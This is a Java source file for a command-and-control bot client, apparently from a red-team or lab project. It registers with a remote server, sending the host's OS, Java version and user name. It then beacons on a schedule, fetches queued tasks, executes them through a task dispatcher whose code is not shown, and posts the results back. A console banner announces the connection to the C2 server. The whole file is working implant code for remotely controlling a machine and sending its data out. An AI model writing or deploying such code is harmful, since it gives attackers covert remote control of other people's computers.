package lab.javelin.agent;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import lab.javelin.agent.tasks.TaskDispatcher;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Duration;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.logging.Logger;

public class ClientLoop {
    private static final Logger log = Logger.getLogger(ClientLoop.class.getName());

    private final Config config;
    private final HttpClient httpClient;
    private final ObjectMapper objectMapper;
    private final TaskDispatcher taskDispatcher;
    private final ScheduledExecutorService scheduler;

    public ClientLoop(Config config) {
        this.config = config;
        this.httpClient = HttpClient.newBuilder()
                .connectTimeout(Duration.ofSeconds(10))
                .build();
        this.objectMapper = new ObjectMapper();
        this.taskDispatcher = new TaskDispatcher();
        this.scheduler = Executors.newScheduledThreadPool(2);
    }

    public void start() {
        log.info("Starting client loop with bot ID: " + config.getBotId());

        // Register with server immediately
        registerBot();

        // Schedule periodic beacon
        Duration interval = config.getBeaconInterval();
        scheduler.scheduleAtFixedRate(
            this::beacon,
            0, // initial delay
            interval.toSeconds(),
            TimeUnit.SECONDS
        );

        // Keep main thread alive
        Runtime.getRuntime().addShutdownHook(new Thread(() -> {
            log.info("Shutting down...");
            scheduler.shutdown();
        }));

        try {
            Thread.currentThread().join();
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private void registerBot() {
        try {
            String payload = objectMapper.writeValueAsString(java.util.Map.of(
                "id", config.getBotId(),
                "os", System.getProperty("os.name"),
                "java", System.getProperty("java.version"),
                "user", System.getProperty("user.name")
            ));

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(config.getServerUrl() + "/api/bots/register"))
                    .header("Authorization", "Bearer " + config.getAuthToken())
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(payload))
                    .build();

            HttpResponse<String> response = httpClient.send(request, HttpResponse.BodyHandlers.ofString());

            if (response.statusCode() == 200) {
                log.info("Successfully registered with server");

                // Display success message
                System.out.println("\n" + "=".repeat(50));
                System.out.println("🎯 AGENT CONNECTED TO C2 SERVER");
                System.out.println("=".repeat(50));
                System.out.println("📡 Server: " + config.getServerUrl());
                System.out.println("🤖 Bot ID: " + config.getBotId());
                System.out.println("⚡ Status: ONLINE - Awaiting commands");
                System.out.println("=".repeat(50));
                System.out.println("📱 Control via mobile browser now available!");
                System.out.println();

            } else {
                log.warning("Registration failed: " + response.statusCode() + " " + response.body());
            }

        } catch (Exception e) {
            log.severe("Registration error: " + e.getMessage());
        }
    }

    private void beacon() {
        try {
            // Send beacon (heartbeat)
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(config.getServerUrl() + "/api/beacon"))
                    .header("Authorization", "Bearer " + config.getAuthToken())
                    .header("X-Bot-ID", config.getBotId())
                    .GET()
                    .build();

            HttpResponse<String> response = httpClient.send(request, HttpResponse.BodyHandlers.ofString());

            if (response.statusCode() == 200) {
                // Check for pending tasks
                JsonNode responseData = objectMapper.readTree(response.body());
                if (responseData.has("tasks")) {
                    JsonNode tasks = responseData.get("tasks");
                    for (JsonNode task : tasks) {
                        handleTask(task);
                    }
                }
            } else {
                log.warning("Beacon failed: " + response.statusCode());
            }

        } catch (Exception e) {
            log.warning("Beacon error: " + e.getMessage());
        }
    }

    private void handleTask(JsonNode task) {
        // Execute task asynchronously
        scheduler.submit(() -> {
            try {
                String taskId = task.get("id").asText();
                String taskType = task.get("type").asText();
                JsonNode params = task.get("params");

                log.info("Executing task: " + taskId + " (" + taskType + ")");

                String result = taskDispatcher.execute(taskType, params);

                // Send result back to server
                sendResult(taskId, "success", result);

            } catch (Exception e) {
                log.severe("Task execution failed: " + e.getMessage());
                String taskId = task.has("id") ? task.get("id").asText() : "unknown";
                sendResult(taskId, "error", e.getMessage());
            }
        });
    }

    private void sendResult(String taskId, String status, String output) {
        try {
            String payload = objectMapper.writeValueAsString(java.util.Map.of(
                "taskId", taskId,
                "status", status,
                "output", output,
                "timestamp", System.currentTimeMillis()
            ));

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(config.getServerUrl() + "/api/results"))
                    .header("Authorization", "Bearer " + config.getAuthToken())
                    .header("X-Bot-ID", config.getBotId())
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(payload))
                    .build();

            HttpResponse<String> response = httpClient.send(request, HttpResponse.BodyHandlers.ofString());

            if (response.statusCode() != 200) {
                log.warning("Failed to send result: " + response.statusCode());
            }

        } catch (Exception e) {
            log.severe("Error sending result: " + e.getMessage());
        }
    }
}